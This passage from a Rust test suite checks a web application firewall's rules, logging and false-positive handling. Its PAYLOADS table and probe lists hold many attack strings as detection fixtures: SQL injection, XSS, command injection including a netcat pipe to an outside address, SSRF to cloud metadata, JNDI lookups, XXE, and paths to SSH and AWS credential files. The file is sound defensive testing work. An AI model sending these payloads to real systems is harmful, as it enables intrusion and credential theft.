        }
        other => panic!("expected Blocked on proxy-header injection, got {other:?}"),
    }
}

#[test]
fn test_proxy_header_legitimate_value_passes() {
    let e = engine();
    let verdict = e.evaluate(
        WafMode::Blocking,
        "/api/v1/foo",
        None,
        &[("x-forwarded-host", "api.example.com")],
        "example.com",
        "10.0.0.1",
    );
    assert_eq!(verdict, WafVerdict::Pass);
}

#[test]
fn test_header_scoped_dispatch_skips_other_headers() {
    // The `chunked, chunked` value on a NON-`transfer-encoding`
    // header must not trip rule 920140 - the dispatch is
    // name-gated.
    let e = engine();
    let verdict = e.evaluate(
        WafMode::Blocking,
        "/",
        None,
        &[("user-agent", "chunked, chunked")],
        "example.com",
        "10.0.0.1",
    );
    assert_eq!(verdict, WafVerdict::Pass);
}

#[test]
fn test_header_scoped_dispatch_case_insensitive() {
    // RFC 9110 says header names are ASCII case-insensitive ;
    // verify the dispatch tolerates `Content-Length` upper-case.
    let e = engine();
    let verdict = e.evaluate(
        WafMode::Blocking,
        "/",
        None,
        &[("Content-Length", "abc")],
        "example.com",
        "10.0.0.1",
    );
    match verdict {
        WafVerdict::Blocked(events) => {
            assert!(events.iter().any(|ev| ev.rule_id == 920100));
        }
        other => panic!("expected Blocked on case-insensitive header dispatch, got {other:?}"),
    }
}

#[test]
fn test_header_scoped_disable_takes_effect() {
    let e = engine();
    assert!(
        e.disable_rule(920140),
        "disable_rule must accept scoped IDs"
    );
    let verdict = e.evaluate(
        WafMode::Blocking,
        "/",
        None,
        &[("transfer-encoding", "chunked, chunked")],
        "example.com",
        "10.0.0.1",
    );
    assert_eq!(verdict, WafVerdict::Pass);
    assert!(e.enable_rule(920140), "enable_rule must accept scoped IDs");
    let verdict2 = e.evaluate(
        WafMode::Blocking,
        "/",
        None,
        &[("transfer-encoding", "chunked, chunked")],
        "example.com",
        "10.0.0.1",
    );
    assert!(matches!(verdict2, WafVerdict::Blocked(_)));
}

/// A disabled header-scoped rule survives the bulk set every restart and
/// every reload applies from the store. It used to be dropped there, so
/// the reload re-enabled it.
#[test]
fn test_set_disabled_rules_keeps_header_scoped_ids() {
    let e = engine();
    assert!(e.disable_rule(920140));
    let persisted = e.disabled_rule_ids();
    e.set_disabled_rules(&persisted);
    assert_eq!(e.disabled_rule_ids(), vec![920140]);
}

#[test]
fn test_list_rules_includes_header_scoped() {
    let e = engine();
    let summaries = e.list_rules();
    assert!(summaries.iter().any(|s| s.id == 920100));
    assert!(summaries.iter().any(|s| s.id == 920120));
    assert!(summaries.iter().any(|s| s.id == 920140));
}

// --- Console warnings ---

std::thread_local! {
    /// The WARN events' field names recorded on this thread, while a
    /// test is collecting them (`warn_fields_during`).
    static WARN_FIELDS: std::cell::RefCell<Option<Vec<Vec<&'static str>>>> =
        const { std::cell::RefCell::new(None) };
}

/// A process-wide subscriber that records, for the threads collecting,
/// the field names of every WARN event in the order a formatter writes
/// them, the message left out. It is global rather than scoped with
/// `with_default` because tracing caches each callsite's interest for
/// the whole process: a test on another thread that reaches a warning
/// first, with no subscriber, would leave it disabled for this one.
struct WarnFieldTap;

struct FieldNames(Vec<&'static str>);

impl tracing::field::Visit for FieldNames {
    fn record_debug(&mut self, field: &tracing::field::Field, _value: &dyn std::fmt::Debug) {
        if field.name() != "message" {
            self.0.push(field.name());
        }
    }
}

impl tracing::Subscriber for WarnFieldTap {
    fn enabled(&self, _metadata: &tracing::Metadata<'_>) -> bool {
        true
    }
    fn new_span(&self, _span: &tracing::span::Attributes<'_>) -> tracing::span::Id {
        tracing::span::Id::from_u64(1)
    }
    fn record(&self, _span: &tracing::span::Id, _values: &tracing::span::Record<'_>) {}
    fn record_follows_from(&self, _span: &tracing::span::Id, _follows: &tracing::span::Id) {}
    fn event(&self, event: &tracing::Event<'_>) {
        if *event.metadata().level() != tracing::Level::WARN {
            return;
        }
        WARN_FIELDS.with(|collected| {
            if let Some(collected) = collected.borrow_mut().as_mut() {
                let mut names = FieldNames(Vec::new());
                event.record(&mut names);
                collected.push(names.0);
            }
        });
    }
    fn enter(&self, _span: &tracing::span::Id) {}
    fn exit(&self, _span: &tracing::span::Id) {}
}

/// The field names of the WARN events `run` emits on this thread.
fn warn_fields_during(run: impl FnOnce()) -> Vec<Vec<&'static str>> {
    static INSTALL: std::sync::Once = std::sync::Once::new();
    INSTALL.call_once(|| {
        tracing::subscriber::set_global_default(WarnFieldTap)
            .expect("no other test in this crate installs a global subscriber");
    });
    WARN_FIELDS.with(|collected| *collected.borrow_mut() = Some(Vec::new()));
    run();
    WARN_FIELDS.with(|collected| collected.borrow_mut().take().unwrap_or_default())
}

/// Every "rules matched" warning, request and body, in both modes, leads
/// with `client_ip`: `host` and `path` carry text the client chose, so a
/// log filter anchored after the message must meet the real address
/// before anything planted there.
#[test]
fn rule_match_warnings_lead_with_the_client_ip() {
    let warnings = warn_fields_during(|| {
        let e = engine();
        for mode in [WafMode::Detection, WafMode::Blocking] {
            e.evaluate(
                mode,
                "/search",
                Some("q=1%20UNION%20SELECT%20*%20FROM%20users"),
                &[],
                "example.com",
                "192.0.2.10",
            );
            e.evaluate_body(
                mode,
                b"username=admin&password=1' OR 1=1--",
                "example.com",
                "192.0.2.10",
            );
        }
    });
    assert_eq!(warnings.len(), 4, "{warnings:?}");
    for fields in &warnings {
        assert_eq!(fields.first(), Some(&"client_ip"), "{fields:?}");
    }
}

// --- Every rule through the engine, and ordinary traffic through every rule ---

/// The built-in rules that `value` trips as a query string.
fn rules_on_query(e: &WafEngine, value: &str) -> Vec<u32> {
    rules_of(e.evaluate(
        WafMode::Detection,
        "/",
        Some(value),
        &[],
        "example.com",
        "192.0.2.10",
    ))
}

fn rules_on_body(e: &WafEngine, body: &[u8]) -> Vec<u32> {
    rules_of(e.evaluate_body(WafMode::Detection, body, "example.com", "192.0.2.10"))
}

fn rules_of(verdict: WafVerdict) -> Vec<u32> {
    match verdict {
        WafVerdict::Pass => Vec::new(),
        WafVerdict::Detected(events) | WafVerdict::Blocked(events) => {
            events.into_iter().map(|event| event.rule_id).collect()
        }
    }
}

/// Payloads each rule on a field is written for. The engine once ran a
/// rule only when a hand-kept list of literals matched first, so a rule
/// whose own tests passed could be one that no request reached.
#[rustfmt::skip]
const PAYLOADS: &[(u32, &[&str])] = &[
    (942100, &["1 union select 2", "1 union\nselect 2", "1 union   select 2", "1 union/**/all"]),
    (942110, &["admin'--", "admin' --", "admin' /*"]),
    (942120, &["1 or 1=1", "1 or 2=2", "1 AND 7 = 7"]),
    (942130, &["sleep(5)", "sleep (5)", "delay(1)", "benchmark (1,2)"]),
    (942140, &["drop table users", "create  index i", "truncate database x"]),
    (942150, &["1;select 1", "1;  delete from t"]),
    (942160, &["extractvalue(1,2)", "updatexml (1,2,3)"]),
    (942170, &["1' OR '1'='1", "' or ''='", "x' and 'a' like 'a", "' or 1=1", "' or true--"]),
    (942180, &["from information_schema.tables", "pg_catalog", "sqlite_master"]),
    (942190, &["char(65)", "concat(0x7e,1)", "unhex( 41"]),
    (942200, &[r#"{"password":{"$regex":".*"}}"#, "user[$exists]=1", r#"{"$or":[]}"#, "a[$ne]=1"]),
    (941100, &["<script>", "< script src=x"]),
    (941110, &["<input autofocus onblur=alert(1)>", "onmouseenter =x", "onsubmit=x", "onkeydown=x"]),
    (941120, &["javascript:alert(1)", "javascript :x"]),
    (941130, &["data:text/html,x", "data: text/html,x"]),
    (941140, &["<iframe src=x>", "< object data=x"]),
    (941150, &["<svg onload=x>", "<svg/a onload =x"]),
    (941160, &["eval('x')", "setTimeout('x')", "setInterval (f)", "constructor('return this')()"]),
    (941170, &["atob('eA==')", "data:text/html;base64,eA==", "data:image/svg+xml;charset=x;base64,eA=="]),
    (930100, &["../../x", r"..\x"]),
    (930110, &["/proc/self", "/.git/config"]),
    (930120, &["a%00.jpg", "a%2500"]),
    (930130, &["/index.php.bak", "/dump.sql.gz", "/.config.swp"]),
    (932100, &["x && id", "x&&id&&y", "x | sh", "x|nc 192.0.2.1 80", "; cat /x", "x&id", "`id`", "|whoami"]),
    (932110, &["`x`", "$(x)"]),
    (932120, &["cat${IFS}x", "echo a | base64 -d |sh"]),
    (932130, &["powershell -enc x", "cmd.exe /c x", "certutil -urlcache", "mshta http://x", "rundll32 x.dll"]),
    (920110, &["x%0d%0aSet-Cookie: a"]),
    (920130, &["url=https%2525253a%2525252f%2525252fx"]),
    (913100, &["sqlmap/1.7", "github.com/projectdiscovery/httpx"]),
    (934100, &["http://169.254.169.254/", "metadata.google.internal"]),
    (934110, &["http://localhost:8080/", "http://[::1]/"]),
    (934120, &["gopher://x", "file:///x"]),
    (934130, &["http://10.0.0.1/", "http://172.20.0.1:80"]),
    (934140, &["{__schema{types{name}}}", "query IntrospectionQuery", "{__type(name:1)"]),
    (934150, &["http://2130706433/", "http://0177.0.0.1/"]),
    (936100, &[r#"<!DOCTYPE a SYSTEM "x">"#, "<! ENTITY a PUBLIC"]),
    (936110, &["<!ENTITY a SYSTEM 'x'>"]),
    (944100, &["${jndi:ldap://x}", "${env:A:-x}"]),
    (944110, &["jndi:ldap:", "jndi : rmi :"]),
    (944120, &["class.module.classLoader.resources", "java.lang.Runtime"]),
    (944130, &["rO0ABXNyABF", r#"O:8:"stdClass""#, "php://filter/x", "aced0005"]),
    (948100, &["{{config}}", "{{ self.x }}"]),
    (948110, &["<%= system('x') %>", "#{ Runtime.x }"]),
    (949100, &["__proto__", r#"constructor["prototype"]"#]),
];

#[test]
fn every_rule_reaches_the_payloads_it_is_written_for() {
    let e = engine();
    let mut missed = Vec::new();
    for rule in e.ruleset.rules() {
        let payloads = PAYLOADS
            .iter()
            .find(|(id, _)| *id == rule.id)
            .map(|(_, payloads)| *payloads)
            .unwrap_or_else(|| panic!("no payload for rule {}", rule.id));
        for payload in payloads {
            // As a client sends it: `+` means a space when raw.
            let sent = payload.replace('+', "%2B");
            if !rules_on_query(&e, &sent).contains(&rule.id) {
                missed.push(format!("query, rule {}: {payload}", rule.id));
            }
            if rule.applies_to_body() && !rules_on_body(&e, sent.as_bytes()).contains(&rule.id) {
                missed.push(format!("body, rule {}: {payload}", rule.id));
            }
        }
    }
    assert!(missed.is_empty(), "{missed:#?}");
}

/// The rules on what is asked for judge the path alone: the same text in
/// a query, a header or a body is a mention of it.
#[test]
fn a_probe_for_an_exposed_file_is_judged_by_the_path() {
    let e = engine();
    let on = |path: &str, query: Option<&str>, headers: &[(&str, &str)]| {
        rules_of(e.evaluate(
            WafMode::Blocking,
            path,
            query,
            headers,
            "example.com",
            "192.0.2.10",
        ))
    };
    for (rule, paths) in [
        (
            913110,
            [
                "//wordpress/wp-includes/wlwmanifest.xml",
                "/wp-includes/%77lwmanifest.xml",
                "/vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php",
                "/vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php/x",
                "/phpunit/src//eval-stdin.php",
                "/wp-includes//wlwmanifest.xml",
                "/_ignition/execute-solution",
                "/boaform/admin/formLogin",
                "/HNAP1/",
            ]
            .as_slice(),
        ),
        (
            930140,
            &[
                "/.git/HEAD",
                "//app/.svn/entries",
                "/.aws/credentials",
                "/.aws//credentials",
                "/.ssh/id_ed25519",
                "/.ssh/./id_rsa",
                "/.htpasswd",
            ],
        ),
    ] {
        for path in paths {
            assert_eq!(on(path, None, &[]), vec![rule], "{path}");
            let referer = format!("https://example.com{path}");
            assert!(
                !on("/", Some(&format!("q={path}")), &[("referer", &referer)]).contains(&rule),
                "{path} as a mention"
            );
            assert!(
                !rules_on_body(&e, path.as_bytes()).contains(&rule),
                "{path}"
            );
        }
        assert!(e.disable_rule(rule));
        assert!(!on(paths[0], None, &[]).contains(&rule));
    }
}

/// What browsers, API clients and users send all day. A rule that trips
/// on one of these takes a Blocking route down.
#[test]
fn ordinary_traffic_trips_no_rule() {
    let e = engine();
    let mut tripped = Vec::new();
    for path in [
        "/api/v1/users/42",
        "/downloads/release-1.2.tar.gz",
        "/downloads/setup.zip",
        "/logs/2026-12-22.log",
        "/files/client.conf",
        "/api/chat.delete",
        "/api/object.save",
        "/team/app.git/info/refs",
        "/.well-known/acme-challenge/token",
        "/wp-login.php",
        "/xmlrpc.php",
        "/wp-admin/admin-ajax.php",
        "/wp-includes/js/jquery/jquery.min.js",
        "/docs/wlwmanifest.xml.html",
        "/dist/app.min.js",
        "/caf%C3%A9/menu%20du%20jour",
    ] {
        let verdict = e.evaluate(
            WafMode::Blocking,
            path,
            None,
            &[],
            "example.com",
            "192.0.2.10",
        );
        tripped.push((path, rules_of(verdict)));
    }
    for query in [
        "page=1&id=5",
        "a=1&id=2&sh=3&php=8&ls=x",
        "sort=-updated&order=desc",
        "q=powershell",
        "q=nuclei+of+atoms",
        "q=black+or+white",
        "$filter=name%20eq%20'a'%20or%20name%20eq%20'b'",
        "next=https%3A%2F%2Fapp.example.com%2F",
        "tags=a,b;c",
        "price=$10&currency=US$",
    ] {
        tripped.push((query, rules_on_query(&e, query)));
    }
    for (name, value) in [
        (
            "cookie",
            "session=abc; id=42; sh=1; php=x; _ga=GA1.2.123.456",
        ),
        ("cookie", "id=5;id=6; nc =7"),
        ("user-agent", "python-httpx/0.27.0"),
        (
            "user-agent",
            "Mozilla/5.0 (Windows NT 10.0; Microsoft Windows 10.0; en-US) PowerShell/7.4.1",
        ),
        (
            "user-agent",
            "Mozilla/5.0 (Linux; U; Android 4.0.3; id-id; GT-P5100) AppleWebKit/534.30",
        ),
        (
            "user-agent",
            "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Safari/537.36",
        ),
        (
            "accept",
            "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
        ),
        ("accept-language", "fr-FR,fr;q=0.9,sh;q=0.8,id;q=0.7"),
        (
            "content-type",
            "multipart/form-data; boundary=----WebKitFormBoundaryabc",
        ),
        ("content-type", "application/json; charset=utf-8"),
        ("content-type", "text/html; charset=\"iso-8859-1\""),
        ("x-title", "Copy of the report"),
        ("x-title", "Move it"),
        ("referer", "https://app.example.com/search?q=a&id=3"),
        (METHOD_FIELD, "GET"),
        (METHOD_FIELD, "PROPFIND"),
        (METHOD_FIELD, "MOVE"),
    ] {
        let verdict = e.evaluate(
            WafMode::Blocking,
            "/",
            None,
            &[(name, value)],
            "example.com",
            "192.0.2.10",
        );
        tripped.push((value, rules_of(verdict)));
    }
    for body in [
        "username=admin&password=securePassword123&id=7",
        r#"{"avatar":"data:image/png;base64,iVBORw0KGgo=","id":5}"#,
        r#"{"text":"The 'cats' and 'dogs' of the main function (see below).\nLearn PowerShell or php & more."}"#,
        r#"{"note":"| id | name |\n| -- | ---- |\n| 1 | it's \u00e9t\u00e9 |"}"#,
        r#"{"html":"&lt;script&gt; is escaped here"}"#,
        r#"{"path":"C:\\new\\id","ratio":"US$ in 2026"}"#,
        "<order><name>Tom &amp; Jerry</name><qty>2 &lt; 3</qty></order>",
        "comment=Copy+the+file+report.old+then+delete+it",
    ] {
        tripped.push((body, rules_on_body(&e, body.as_bytes())));
    }
    tripped.retain(|(_, rules)| !rules.is_empty());
    assert!(tripped.is_empty(), "{tripped:#?}");
}

#[test]
fn a_payload_escaped_as_its_format_allows_is_still_found() {
    let e = engine();
    for (body, rule) in [
        (r#"{"q":"1\u0027 \u006fr \u00271\u0027=\u00271"}"#, 942170),
        (r#"{"html":"\u003cscript\u003ealert(1)"}"#, 941100),
        (r#"{"html":"<\/a><\u0073cript>"}"#, 941100),
        ("<q>1&#x27; or &#39;1&apos;=&apos;1</q>", 942170),
        ("<html>&lt;script&gt;</html>", 941100),
    ] {
        assert!(rules_on_body(&e, body.as_bytes()).contains(&rule), "{body}");
    }
}

/// One finding however many readings of the body show it.
#[test]
fn a_payload_found_in_both_readings_is_one_event() {
    let e = engine();
    let body = br#"{"a":"<script>","b":"\n"}"#;
    assert_eq!(rules_on_body(&e, body), vec![941100]);
}

#[test]
fn a_body_in_utf16_or_utf32_is_read() {
    let e = engine();
    let text = "<!DOCTYPE x [<!ENTITY e SYSTEM \"file:///x\">]><x/>";
    let bodies: [Vec<u8>; 3] = [
        text.encode_utf16().flat_map(u16::to_le_bytes).collect(),
        text.encode_utf16().flat_map(u16::to_be_bytes).collect(),
        text.chars()
            .flat_map(|c| u32::from(c).to_le_bytes())
            .collect(),
    ];
    for body in bodies {
        assert!(rules_on_body(&e, &body).contains(&936110));
    }
}

#[test]
fn an_encoding_the_rules_cannot_read_is_an_event_until_disabled() {
    let e = engine();
    let declared = |value: &str| {
        rules_of(e.evaluate(
            WafMode::Blocking,
            "/",
            None,
            &[("content-type", value)],
            "example.com",
            "192.0.2.10",
        ))
    };
    let in_the_body = br#"<?xml version="1.0" encoding="UTF-7"?><a/>"#;
    for value in [
        "application/json; charset=ibm037",
        "application/json;CHARSET = \"utf-7\"",
        "text/xml; charset=utf-8; charset=unicode_escape",
    ] {
        assert_eq!(declared(value), vec![UNREADABLE_ENCODING_RULE], "{value}");
    }
    assert_eq!(
        rules_on_body(&e, in_the_body),
        vec![UNREADABLE_ENCODING_RULE]
    );
    assert!(e.disable_rule(UNREADABLE_ENCODING_RULE));
    assert_eq!(
        declared("application/json; charset=ibm037"),
        Vec::<u32>::new()
    );
    assert_eq!(rules_on_body(&e, in_the_body), Vec::<u32>::new());
}

#[test]
fn an_event_keeps_the_start_of_what_matched() {
    let e = engine();
    let refused = e.replace_custom_rules(vec![CustomRule {
        id: 100_001,
        description: "anything after a marker".into(),
        category: RuleCategory::ProtocolViolation,
        pattern: "marker.*".into(),
        severity: 3,
        enabled: true,
    }]);
    assert!(refused.is_empty(), "{refused:?}");
    let long = format!("marker{}", "é".repeat(50_000));
    let verdict = e.evaluate(
        WafMode::Blocking,
        "/",
        None,
        &[("x-note", &long)],
        "example.com",
        "192.0.2.10",
    );
    let WafVerdict::Blocked(events) = verdict else {
        panic!("{verdict:?}");
    };
    assert!(events[0].matched_value.starts_with("marker"));
    assert!(events[0].matched_value.len() <= 1024);
}

#[test]
fn a_dangerous_method_is_judged_by_the_method() {
    let e = engine();
    for method in ["TRACE", "DEBUG"] {
        let verdict = e.evaluate(
            WafMode::Blocking,
            "/",
            None,
            &[(METHOD_FIELD, method)],
            "example.com",
            "192.0.2.10",
        );
        assert_eq!(rules_of(verdict), vec![920150], "{method}");
    }
}
